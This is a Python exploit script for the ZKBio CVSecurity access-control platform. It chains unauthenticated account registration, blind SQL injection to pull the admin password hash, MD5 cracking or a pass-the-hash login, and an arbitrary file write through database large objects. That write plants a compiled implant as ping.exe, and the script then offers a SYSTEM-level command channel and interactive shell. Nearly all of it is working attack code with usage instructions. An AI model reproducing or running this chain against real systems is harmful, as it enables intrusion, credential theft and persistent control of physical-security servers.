#!/usr/bin/env python3
"""
ZKBio CVSecurity - FULL CHAIN, zero credentials -> persistent 8098-only command channel
=========================================================================================
Everything is HTTP to port 8098 only.

  STAGE 1  unauth PERS register + login           (/token/register/saveUser, /token/login)
  STAGE 2  blind SQLi exfil of admin hash          (attSign.do?list WHERE-clause oracle)
           + MD5 crack (unsalted) -> admin password
  STAGE 3  admin web login                         (bioLogin.do + login.do)
  STAGE 4  implant: compile a .NET EXE (csc.exe) and plant it as
           <jre8>/bin/ping.exe via chunked SQLi file write
           (CreateProcess resolves "ping" from the java.exe dir first)
  STAGE 5  command channel (no further exploitation, no SQLi per command):
             attacker -> GET /baseManagementPing.do?ping&ip=<CMD>   (ip IS the
                         command; the implant runs cmd /c <CMD> as SYSTEM)
             attacker -> GET /upload/zkout.txt                      (output,
                         anonymous static handler - instant, plain HTTP)

The implant persists across service restarts (file-based). It behaves like
ping when invoked without a command argument.

Usage:
  # full chain, zero credentials, then run one command:
  py poc_full_chain_rce.py --exec "whoami.exe /priv"

  # known admin password (skip stages 1-2):
  py poc_full_chain_rce.py --admin-password Pass1234 --exec "net user"

  # implant already planted: just use the channel:
  py poc_full_chain_rce.py --admin-password Pass1234 --implant-only --shell

  # interactive shell:
  py poc_full_chain_rce.py --admin-password Pass1234 --implant-only --shell

  # de-implant (restore genuine ping.exe - remote rollback):
  py poc_full_chain_rce.py --admin-password Pass1234 --restore
"""
import argparse
import hashlib
import http.cookiejar
import json
import os
import random
import ssl
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

PERS_PASSWORD = "Poc12345!"
HEX = "0123456789abcdef"
CHUNK = 1152  # bytes per lo_put (URL < ~3KB)
CSC = r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe"
PING_TARGET = "D:/Program Files/ZKBioCVSecurity/jre8/jre/bin/ping.exe"
OUT_FILE = ("D:/Program Files/ZKBioCVSecurity/service/zkbiosecurity/"
            "BioSecurityFile/upload/zkout.txt")

class Progress:
    """In-place extraction progress: a fixed line of underscores that gets
    filled in as characters are recovered (thread-safe)."""

    def __init__(self, length):
        self.lock = threading.Lock()
        self.chars = ["_"] * length
        self.printed = False

    def set(self, pos, ch):
        with self.lock:
            if self.chars[pos - 1] != ch:
                self.chars[pos - 1] = ch
                sys.stdout.write("\r" + "".join(self.chars) + " ")
                sys.stdout.flush()

    def finish(self):
        sys.stdout.write("\r" + "".join(self.chars) + "\n")
        sys.stdout.flush()


WORDLIST = [
    "Pass1234", "admin", "admin123", "Admin123", "Admin@123", "123456",
    "12345678", "password", "Passw0rd", "P@ssw0rd", "zkteco", "ZKTeco@123",
    "Zkteco123", "ZKBio123", "zkbio123", "Zktek@123", "zk123456", "ZKTeco123",
    "ZKTeco", "ZKTeco2023", "Admin@2023", "88888888", "abc123", "ZKAdmin",
]

CS_SOURCE = r"""
using System;
using System.Diagnostics;
using System.IO;

class P
{
    static void Main(string[] args)
    {
        try
        {
            // argv[1] (the "ip" parameter of the ping endpoint) IS the command.
            // Output path is RELATIVE to the JVM's CWD - the same root the
            // /upload/** handler resolves "BioSecurityFile" against, so this
            // works regardless of where the app is installed.
            string outFile = "BioSecurityFile/upload/zkout.txt";
            string cmd = args.Length > 0 ? args[0] : "";
            if (cmd.Length > 0)
            {
                File.WriteAllText(outFile, "");   // clear stale output
                Process.Start(new ProcessStartInfo("cmd.exe",
                    "/c " + cmd + " > \"" + outFile + "\" 2>&1")
                { UseShellExecute = false, CreateNoWindow = true }).WaitForExit();
                Console.WriteLine("OK");
                return;
            }
            // behave like ping when idle
            string target = args.Length > 0 ? args[0] : "?";
            Console.WriteLine("Pinging " + target + " with 32 bytes of data:");
            Console.WriteLine("Reply from " + target + ": bytes=32 time<1ms TTL=128");
        }
        catch (Exception) { }
    }
}
"""


class Client:
    def __init__(self, base, proxy=None):
        self.base = base
        self.proxy = proxy
        self.cj = http.cookiejar.CookieJar()
        handlers = [
            urllib.request.HTTPCookieProcessor(self.cj),
            urllib.request.HTTPSHandler(context=ctx),
        ]
        if proxy:
            # route http and https through the same proxy (any ProxyHandler
            # goes first so cookies/TLS are handled after the tunnel)
            handlers.insert(0, urllib.request.ProxyHandler(
                {"http": proxy, "https": proxy}))
        self.opener = urllib.request.build_opener(*handlers)

    def req(self, path, data=None, timeout=30):
        h = {"Accept": "*/*"}
        body = None
        if isinstance(data, dict):
            body = json.dumps(data).encode()
            h["Content-Type"] = "application/json"
        elif isinstance(data, str):
            body = data.encode()
            h["Content-Type"] = "application/x-www-form-urlencoded"
        r = urllib.request.Request(self.base + path, data=body, headers=h)
        try:
            with self.opener.open(r, timeout=timeout) as resp:
                return resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.read().decode("utf-8", "replace")

    # ---------------- auth ----------------
    def web_login(self, username, password, md5_password=False, login_type=None):
        self.req("/bioLogin.do")
        pwd = hashlib.md5(password.encode()).hexdigest() if md5_password else password
        params = {"username": username, "password": pwd}
        if login_type:
            params["loginType"] = login_type
        r = self.req("/login.do", urllib.parse.urlencode(params))
        return '"success":true' in r or '"ret":"ok"' in r

    # ---------------- SQLi primitives ----------------
    def side_effect(self, cond):
        p = ("x') or ((1/(case when (1=2) then 0 else (select(1) from (select("
             + cond + ") from (select(lo_create(0)) as lo_oid) t2) t) end))>0) or ('a'='a")
        body = self.req("/authUser.do?list&sortName=username&sortOrder=desc&username="
                        + urllib.parse.quote(p, safe=""))
        return '"total_count"' in body

    def bool_oracle(self, cond):
        p = ("x') or ((1/(case when (" + cond + ") then 0 else 1 end))>0) or ('a'='a")
        body = self.req("/authUser.do?list&sortName=username&sortOrder=desc&username="
                        + urllib.parse.quote(p, safe=""))
        return '"ret":"400"' in body

    def find_newest_oid(self, start=2 ** 31):
        """Binary-search the highest large-object oid (~31 probes).

        The upper bound must cover the whole oid space - a fixed 100k cap
        breaks on clusters where the oid counter has grown past it (then a
        non-existent oid is returned and lo_put errors). The found oid is
        verified to exist before returning.
        """
        lo, hi = 0, start
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if self.bool_oracle(
                    f"(select(1) from pg_largeobject_metadata where oid>{mid}) "
                    f"is not null"):
                lo = mid
            else:
                hi = mid - 1
        if lo and not self.bool_oracle(
                f"(select(1) from pg_largeobject_metadata "
                f"where oid={lo}) is not null"):
            return None
        return lo if lo else None

    def file_exists(self, path):
        """True if the file exists (lo_import succeeds vs errors)."""
        ok = self.side_effect(f"lo_import('{path}')")
        if ok:
            # unlink the LO(s) the import just created (count+list queries)
            for _ in range(2):
                oid = self.find_newest_oid()
                if not oid:
                    break
                self.unlink(oid)
        return ok

    def _parallel_map(self, func, items, threads):
        """Run func(client, item) for each item across `threads` workers.

        Each worker gets its own Client with a cookie jar seeded from the
        shared SESSION cookie, so concurrent requests don't race the shared
        jar. Returns {item: result}.
        """
        if threads <= 1 or len(items) <= 1:
            return {i: func(self, i) for i in items}
        import threading
        session_cookie = None
        for c in self.cj:
            if c.name == "SESSION":
                session_cookie = c
                break
        results = {}
        errors = []
        lock = threading.Lock()
        queue = list(items)

        def make_worker():
            w = Client(self.base, proxy=getattr(self, "proxy", None))
            w.debug = getattr(self, "debug", False)
            if session_cookie:
                rest = getattr(session_cookie, "rest",
                               getattr(session_cookie, "_rest", {}))
                w.cj.set_cookie(http.cookiejar.Cookie(
                    session_cookie.version, session_cookie.name,
                    session_cookie.value, session_cookie.port,
                    session_cookie.port_specified, session_cookie.domain,
                    session_cookie.domain_specified,
                    session_cookie.domain_initial_dot, session_cookie.path,
                    session_cookie.path_specified, session_cookie.secure,
                    session_cookie.expires, session_cookie.discard,
                    session_cookie.comment, session_cookie.comment_url, rest))
            return w

        def run():
            try:
                w = make_worker()
            except Exception as e:
                with lock:
                    errors.append(f"worker init: {type(e).__name__}: {e}")
                return
            while True:
                with lock:
                    if not queue:
                        return
                    item = queue.pop(0)
                try:
                    results[item] = func(w, item)
                except Exception as e:
                    with lock:
                        errors.append(f"item {item}: {type(e).__name__}: {e}")

        workers = [threading.Thread(target=run) for _ in range(threads)]
        for t in workers:
            t.start()
        for t in workers:
            t.join()
        if errors:
            sys.exit("[-] worker errors: " + "; ".join(errors[:5]))
        return results

    def blind_extract(self, expr, maxlen=120, threads=1):
        """Blind-extract a string expression (substr-based, positions are
        independent -> parallelizable with --threads).

        Falls back to the lexicographic extraction when the filter sanitizer
        strips substr (every comparison then errors -> the extraction would
        grind through maxlen positions of chr(255)).
        """
        # detection: a known-FALSE substr comparison must be a grid on clean
        # deployments; on sanitizer-gated ones the stripped substr errors (400)
        probe = self.bool_oracle(f"ascii(substr('abc',1,1))>200")
        if probe:
            print("[*] substr stripped by the filter sanitizer - "
                  "lexicographic extraction for string values")
            return self.blind_extract_lexi(expr, maxlen=maxlen)

        prog = Progress(min(maxlen, 64))
        sys.stdout.write("".join(prog.chars) + " ")
        sys.stdout.flush()

        def work(client, pos):
            lo, hi = 32, 126
            while lo < hi:
                mid = (lo + hi) // 2
                cond = f"ascii(substr(({expr}),{pos},1))>{mid}"
                if client.bool_oracle(cond):
                    lo = mid + 1
                else:
                    hi = mid
                time.sleep(0.02)
            if pos <= len(prog.chars):
                prog.set(pos, chr(lo))
            return chr(lo)

        # extract in chunks, stopping at the first double-space (end marker)
        out = ""
        pos = 1
        while pos <= maxlen:
            chunk = list(range(pos, min(pos + max(8, threads * 8), maxlen + 1)))
            res = self._parallel_map(work, chunk, threads)
            out += "".join(res[p] for p in chunk)
            idx = out.find("  ")
            if idx != -1:
                prog.finish()
                return out[:idx]
            pos += len(chunk)
        prog.finish()
        return out

    def blind_extract_lexi(self, expr, maxlen=120):
        """Sanitizer-proof extraction of a variable-length string via padded
        string comparisons: (expr) > '<prefix><c><z-padding>'. No functions,
        no '%'. The z-padding pins the position; the 'space' terminator
        detects the end of the value.
        """
        CH = [chr(c) for c in range(32, 127)]  # sorted printable
        prog = Progress(min(maxlen, 64))
        sys.stdout.write("".join(prog.chars) + " ")
        sys.stdout.flush()
        out = ""
        for pos in range(1, maxlen + 1):
            pad = "z" * (64 - pos) if pos < 64 else ""
            lo, hi = 0, len(CH) - 1
            while lo < hi:
                mid = (lo + hi) // 2
                cmp_str = out + CH[mid] + pad
                cond = f"({expr})>'{cmp_str}'"
                if self.bool_oracle(cond):
                    lo = mid + 1
                else:
                    hi = mid
                time.sleep(0.02)
            ch = CH[lo]
            if ch == " " and out.endswith(" "):
                prog.finish()
                return out
            out += ch
            if pos <= len(prog.chars):
                prog.set(pos, ch)
        prog.finish()
        return out

    COMMON_ROOTS = [
        "C:/Program Files/ZKBioCVSecurity",
        "D:/Program Files/ZKBioCVSecurity",
        "C:/Program Files (x86)/ZKBioCVSecurity",
        "D:/Program Files (x86)/ZKBioCVSecurity",
        "C:/ZKBioCVSecurity", "D:/ZKBioCVSecurity",
        "C:/Program Files/ZKBioSecurity", "D:/Program Files/ZKBioSecurity",
        "C:/ZKBioSecurity", "D:/ZKBioSecurity",
        "C:/Program Files/ZKTeco", "D:/Program Files/ZKTeco",
        "C:/ZKTeco", "D:/ZKTeco",
        "E:/Program Files/ZKBioCVSecurity", "E:/ZKBioCVSecurity",
    ]
    COMMON_JRES = ["jre8/jre/bin/java.exe", "jre/bin/java.exe",
                   "jre8/bin/java.exe", "jdk/jre/bin/java.exe"]

    def file_exists_fast(self, path):
        """1-request existence check (lo_import success vs error)."""
        return self.side_effect(f"lo_import('{path}')")

    def discover_install(self, threads=1):
        """Find the java.exe directory (plant target).

        Fast path first: probe common install roots (1 request each). Slow
        path only as a fallback: extract PG's data_directory via the blind
        oracle and derive the root from the standard ZKTeco layout.
        """
        print("[*] discovering install path - scanning common install roots")
        for root in self.COMMON_ROOTS:
            for jre in self.COMMON_JRES:
                cand = f"{root}/{jre}"
                if self.file_exists_fast(cand):
                    print(f"[+] java.exe at {cand}")
                    return "/".join(cand.split("/")[:-1])
        print("[-] common roots missed - extracting data_directory "
              "(slower, ~2-10 min)")
        data_dir = self.blind_extract("current_setting('data_directory')",
                                   threads=threads).strip()
        print(f"[+] data_directory = {data_dir}")
        data_dir = data_dir.replace("\\", "/")
        suffixes = ["service/zkpostgre/data", "zkpostgre/data", "pgsql/data",
                    "postgresql/data", "data"]
        roots = []
        for suf in suffixes:
            if data_dir.endswith(suf):
                roots.append(data_dir[:-len(suf)].rstrip("/"))
        roots += [data_dir[:-5] if data_dir.endswith("/data") else data_dir]
        for root in dict.fromkeys(roots):
            for jre in self.COMMON_JRES:
                cand = f"{root}/{jre}"
                if self.file_exists_fast(cand):
                    print(f"[+] java.exe at {cand}")
                    return "/".join(cand.split("/")[:-1])
        sys.exit("[-] could not derive install path - pass --target explicitly")

    def unlink(self, oid):
        try:
            self.side_effect(f"lo_unlink({oid})")
        except Exception:
            pass

    def write_file(self, data, target):
        """Arbitrary binary file write via chunked lo_put + lo_export."""
        assert self.side_effect("lo_create(0)"), "lo_create failed"
        oid = self.find_newest_oid()
        assert oid, "LO oid not found"
        for off in range(0, len(data), CHUNK):
            chunk = data[off:off + CHUNK]
            assert self.side_effect(
                f"lo_put({oid},{off},decode('{chunk.hex()}','hex'))"), \
                f"lo_put chunk @{off} failed"
        assert self.side_effect(f"lo_export({oid},'{target}')"), "lo_export failed"
        self.unlink(oid)
        return True

    def read_file(self, path, maxlen=65536):
        """Blind file read via lo_import + get_byte (8 probes/byte).

        Binary-searches the file SIZE first (octet_length), then reads exactly
        that many bytes - out-of-range bytes read as 0xff (no clean EOF byte).
        """
        assert self.side_effect(f"lo_import('{path}')"), "lo_import failed"
        oid = self.find_newest_oid()
        assert oid, "oid not found"
        size = self._file_size(oid, maxlen)
        out = bytearray()
        for pos in range(size):
            lo, hi = 0, 255
            while lo < hi:
                mid = (lo + hi) // 2
                if self.bool_oracle(f"get_byte(lo_get({oid},0,65536),{pos})>{mid}"):
                    lo = mid + 1
                else:
                    hi = mid
                time.sleep(0.02)
            out.append(lo)
        self.unlink(oid)
        return bytes(out)

    def _file_size(self, oid, maxlen):
        lo, hi = 0, maxlen
        while lo < hi:
            mid = (lo + hi) // 2
            if self.bool_oracle(f"octet_length(lo_get({oid},0,65536))>{mid}"):
                lo = mid + 1
            else:
                hi = mid
            time.sleep(0.02)
        return lo

    # ---------------- stage 1: zero-credential admin discovery ----------------
    def register_pers(self):
        pin = json.loads(self.req("/token/register/getPersPin"))["data"]["pin"]
        mobile = "155" + "".join(random.choices("0123456789", k=8))
        email = f"pocchan{random.randrange(10**8):08d}@test.com"
        r = self.req("/token/register/saveUser",
                     {"pin": pin, "name": "POC Cmd Chan", "password": PERS_PASSWORD,
                      "mobile": mobile, "email": email})
        assert '"ret":"ok"' in r, f"register failed: {r[:150]}"
        r = self.req("/token/login",
                     {"loginType": "PERS", "phoneNumber": pin, "password": PERS_PASSWORD})
        token = json.loads(r)["data"]["token"]
        assert self.web_login(pin, PERS_PASSWORD, login_type="PERS"), "PERS web login"
        return pin, token

    def att_sign_oracle(self, token, cond):
        payload = f"1') or ((1/(case when ({cond}) then 0 else 1 end))>0) or ('a'='a"
        body = self.req(f"/attSign.do?list&sortName=id&sortOrder=desc"
                        f"&access_token={token}"
                        f"&personPin={urllib.parse.quote(payload, safe='')}")
        return '"ret":"400"' in body

    def gup_oracle(self, token, cond):
        """Oracle on /api/v1/user/getUserPage filter - pers-web core module,
        works with only the anonymous PERS token (deployment-proof)."""
        f = f"x') or ((1/(case when ({cond}) then 0 else 1 end))>0) or ('a'='a"
        body = self.req(f"/api/v1/user/getUserPage?access_token={token}",
                        {"filter": f, "deptId": "", "page": 1, "pageSize": 5})
        return '"ret":"400"' in body

    def gup_lexi_oracle(self, token, cmp_str):
        """Lexicographic oracle: TRUE iff auth_user.login_pwd > cmp_str.

        Function-free and '%'-free - survives filter sanitizers that strip
        substr/length/etc. The where-form is used: 'order by ... limit(1)'
        inside the scalar subquery hangs the app (auto-count rewrite breaks).
        """
        subq = ("(select(login_pwd) from auth_user "
                "where (username='admin'))")
        f = (f"x') or ((1/(case when ({subq}>'{cmp_str}') then 0 else 1 end))"
             f">0) or ('a'='a")
        body = self.req(f"/api/v1/user/getUserPage?access_token={token}",
                        {"filter": f, "deptId": "", "page": 1, "pageSize": 5})
        return '"ret":"400"' in body

    def exfil_lexi(self, token, maxlen=32, threads=1):
        """Lexicographic (string-comparison) hash extraction - no substr.

        Binary-search the sorted hex charset c where
        login_pwd > '<prefix><c><z-padding>' flips. The comparison string is
        padded with 'z' to 32 chars - a bare 'pwd > <c>' is ambiguous
        ('823d' > '8' is TRUE because the string is longer).

        Positions are sequential (prefix dependency), but with --threads>1
        the per-position probe is a parallel jump search over the whole hex
        charset: one round trip per character instead of the binary search's
        four (only helps when the server handles concurrent requests).
        """
        print(f"[*] lexicographic extraction (no substr, no %) - "
              f"32-char padded comparisons"
              + (", parallel charset probe" if threads > 1 else ""))
        assert self.gup_lexi_oracle(token, "0" + "z" * 31), \
            "lexi oracle not firing"
        prog = Progress(32)
        sys.stdout.write("".join(prog.chars) + " ")
        sys.stdout.flush()
        out = ""
        for pos in range(1, maxlen + 1):
            pad = "z" * (maxlen - pos)
            if threads > 1:
                res = self._parallel_map(
                    lambda client, c: client.gup_lexi_oracle(
                        token, out + c + pad),
                    list(HEX), threads)
                idx = sum(1 for c in HEX if res.get(c))
                ch = HEX[idx] if idx < len(HEX) else HEX[-1]
            else:
                lo, hi = 0, len(HEX) - 1
                while lo < hi:
                    mid = (lo + hi) // 2
                    cmp_str = out + HEX[mid] + pad
                    if self.gup_lexi_oracle(token, cmp_str):
                        lo = mid + 1
                    else:
                        hi = mid
                    time.sleep(0.05)
                ch = HEX[lo]
            out += ch
            prog.set(pos, ch)
        prog.finish()
        return out

    def exfil_admin_hash(self, token, force_lexi=False, threads=1):
        if force_lexi:
            print("[*] oracle: getUserPage (lexicographic - forced)")
            return self.exfil_lexi(token, threads=threads)
        # detection: a known-FALSE substr comparison must be a grid on clean
        # deployments; on sanitizer-gated ones the stripped substr errors (400)
        probe = self.gup_oracle(token, "ascii(substr('abc',1,1))>200")
        if probe:
            if self.gup_oracle(token, "1=1"):
                print("[*] getUserPage filter sanitizes substr - "
                      "lexicographic extraction")
                return self.exfil_lexi(token, threads=threads)
        elif self.gup_oracle(token, "1=1"):
            label = "getUserPage (substr)"
            print(f"[*] oracle: {label}")
            return self._exfil_binary(
                lambda client: lambda cond: client.gup_oracle(token, cond),
                threads)
        assert self.att_sign_oracle(token, "1=1"), (
            "attSign oracle not firing - need >=1 att_sign row (any user)")
        assert not self.att_sign_oracle(token, "1=2"), "oracle misbehaving"
        print("[*] oracle: attSign")
        return self._exfil_binary(
            lambda client: lambda cond: client.att_sign_oracle(token, cond),
            threads)

    def _exfil_binary(self, oracle_factory, threads=1):
        """Shared substr-based binary search over the hex charset.

        The 32 positions are independent -> parallelized across `threads`
        workers (each worker runs oracle_factory(client) for its own client).
        Progress is shown in place as characters are recovered.
        """
        prog = Progress(32)
        prog.printed = True  # print the initial underscore line
        sys.stdout.write("".join(prog.chars) + " ")
        sys.stdout.flush()

        def work(client, pos):
            oracle = oracle_factory(client)
            lo, hi = 0, len(HEX) - 1
            while lo < hi:
                mid = (lo + hi) // 2
                cond = (f"ascii(substr((select(login_pwd) from auth_user "
                        f"where (username='admin')),{pos},1))>ascii('{HEX[mid]}')")
                if oracle(cond):
                    lo = mid + 1
                else:
                    hi = mid
                time.sleep(0.05)
            prog.set(pos, HEX[lo])
            return HEX[lo]

        res = self._parallel_map(work, list(range(1, 33)), threads)
        prog.finish()
        result = "".join(res[p] for p in range(1, 33))
        return result

    # ---------------- stage 4: implant ----------------
    def build_implant(self):
        if not os.path.exists(CSC):
            sys.exit(f"[-] csc.exe not found at {CSC}")
        src = os.path.join(tempfile.gettempdir(), "zkimplant.cs")
        exe = os.path.join(tempfile.gettempdir(), "zkimplant.exe")
        open(src, "w").write(CS_SOURCE)
        r = subprocess.run([CSC, "/nologo", "/target:exe", f"/out:{exe}", src],
                           capture_output=True, text=True)
        assert r.returncode == 0, f"csc failed: {r.stderr[:200]}"
        return open(exe, "rb").read()

    def plant(self, exe_bytes, target):
        print(f"[*] planting implant ({len(exe_bytes)}B) -> {target}")
        self.write_file(exe_bytes, target)

    def restore(self, target_dir=None):
        """De-implant: overwrite the planted ping.exe with the GENUINE Windows
        ping.exe (read from System32 via the blind file-read primitive) and
        zero the output file. The implant is gone, the ping endpoint runs the
        real binary again, and the leftover file is byte-identical to the OS
        one - a clean remote rollback, port 8098 only.
        """
        print("[*] restore: reading genuine C:/Windows/System32/ping.exe")
        assert self.side_effect("lo_import('C:/Windows/System32/ping.exe')"), \
            "lo_import of System32 ping.exe failed"
        oid = self.find_newest_oid()
        assert oid, "oid not found"
        if target_dir is None:
            target_dir = self.discover_install()
        target = target_dir + "/ping.exe"
        print(f"[*] restore: writing genuine ping.exe -> {target}")
        assert self.side_effect(f"lo_export({oid},'{target}')"), "lo_export failed"
        self.unlink(oid)
        print("[*] restore: zeroing the implant output file")
        try:
            self.write_file(b"", OUT_FILE)
        except AssertionError:
            pass
        print("[+] restore complete - environment de-implanted")

    # ---------------- stage 5: command channel ----------------
    def exec_command(self, command):
        """ip param = command; output fetched via the anonymous /upload static."""
        print(f"[*] command: {command}")
        self.req("/baseManagementPing.do?ping&ip=" + urllib.parse.quote(command))
        out = ""
        for attempt in range(10):
            time.sleep(1)
            try:
                with self.opener.open(
                        urllib.request.Request(self.base + "/upload/zkout.txt",
                                               headers={"Accept": "*/*"}),
                        timeout=10) as resp:
                    out = resp.read().decode("utf-8", "replace")
            except Exception:
                continue
            if out.strip():
                break
        text = out.strip()
        print("[+] output:")
        print("-" * 60)
        print(text if text else "(empty - command produced no output)")
        print("-" * 60)
        return text


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="https://127.0.0.1:8098")
    ap.add_argument("--admin-password", default=None,
                    help="known admin password (skips register/exfil)")
    ap.add_argument("--admin-hash", default=None,
                    help="known admin login_pwd hash - logs in via "
                         "pass-the-hash (login.do compares the submitted "
                         "value directly to login_pwd; no crack needed)")
    ap.add_argument("--implant-only", action="store_true",
                    help="implant already planted - skip stages 1-4")
    ap.add_argument("--exec", default=None, help="run one command and exit")
    ap.add_argument("--shell", action="store_true",
                    help="interactive command shell")
    ap.add_argument("--exe", default=None,
                    help="prebuilt implant exe (skip csc compile)")
    ap.add_argument("--target", default=None,
                    help="plant/restore target dir (auto-discovered from PG "
                         "data directory if omitted)")
    ap.add_argument("--restore", action="store_true",
                    help="de-implant: overwrite the planted ping.exe with the "
                         "genuine System32 ping.exe and exit")
    ap.add_argument("--threads", type=int, default=1,
                    help="parallel probe workers for the substr-based "
                         "extractions (hash + install path); sequential "
                         "lexicographic extractions ignore this")
    ap.add_argument("--lexi", action="store_true",
                    help="force the lexicographic (function-free) hash "
                         "extraction for sanitizer-gated deployments")
    ap.add_argument("--proxy", default=None,
                    help="route all requests through an HTTP(S) proxy, e.g. "
                         "http://127.0.0.1:8080 or "
                         "http://user:pass@host:port (also used by the "
                         "--threads workers and the /upload output fetch)")
    args = ap.parse_args()

    args.base = args.base.rstrip("/")  # trailing slash would double-join paths
    c = Client(args.base, proxy=args.proxy)
    print(f"[*] target: {args.base}")
    if args.proxy:
        print(f"[*] proxy: {args.proxy}")

    # ---------------- stages 1-3: get admin session ----------------
    cred_is_hash = False  # True = the login sends the stored hash as-is (pass-the-hash)
    if args.admin_password:
        print(f"[*] using supplied admin password (skipping register/exfil)")
    elif args.admin_hash:
        print(f"[*] using supplied admin hash (pass-the-hash login)")
        cred_is_hash = True
        args.admin_password = args.admin_hash
    elif args.implant_only:
        print("[-] --implant-only requires --admin-password (or --admin-hash)")
        sys.exit(1)
    else:
        print("=" * 60)
        print("STAGE 1: zero-credential admin discovery")
        pin, token = c.register_pers()
        print(f"[+] PERS user {pin} registered + logged in")
        print(f"[*] exfiltrating admin hash (blind SQLi): ", end="", flush=True)
        hexhash = c.exfil_admin_hash(token, force_lexi=args.lexi,
                            threads=args.threads)
        plain = None
        for cand in WORDLIST:
            if hashlib.md5(cand.encode()).hexdigest() == hexhash:
                plain = cand
                break
        if plain:
            print(f"[+] MD5 cracked: {plain}")
            args.admin_password = plain
        else:
            # pass-the-hash: login.do compares the submitted value directly
            # to login_pwd, so the stored hash itself is a valid password
            print(f"[*] hash {hexhash} not in dictionary - trying "
                  f"pass-the-hash login (hash used directly as password)")
            if c.web_login("admin", hexhash, md5_password=False):
                print("[+] PASS-THE-HASH login succeeded")
                cred_is_hash = True
                args.admin_password = hexhash
            else:
                sys.exit(f"[-] pass-the-hash login failed for {hexhash} - "
                         f"rerun with --admin-password <pwd>")

    print("=" * 60)
    print("STAGE 3: admin web login")
    assert c.web_login("admin", args.admin_password,
                       md5_password=not cred_is_hash), "admin login failed"
    print("[+] admin session ready")

    # ---------------- restore mode: de-implant and exit ----------------
    if args.restore:
        c.restore(args.target)
        return

    # ---------------- stage 4: plant the implant ----------------
    if not args.implant_only:
        print("=" * 60)
        print("STAGE 4: implant")
        exe = open(args.exe, "rb").read() if args.exe else c.build_implant()
        if args.target:
            target = args.target
        else:
            jre_dir = c.discover_install(threads=args.threads)
            target = jre_dir + "/ping.exe"
        c.plant(exe, target)
        print("[+] implant planted - command channel live")
    else:
        print("[*] --implant-only: skipping stages 1-4")

    # ---------------- stage 5: commands ----------------
    print("=" * 60)
    if args.exec:
        c.exec_command(args.exec)
    elif args.shell:
        print("[*] interactive shell - type commands, 'exit' to quit")
        while True:
            try:
                cmd = input("zk> ").strip()
            except (EOFError, KeyboardInterrupt):
                break
            if not cmd:
                continue
            if cmd.lower() in ("exit", "quit"):
                break
            c.exec_command(cmd)
    else:
        print("[*] implant ready. Use --exec '<cmd>' or --shell")
        print(f"[*] (with --implant-only --admin-password {args.admin_password!r})")


if __name__ == "__main__":
    main()
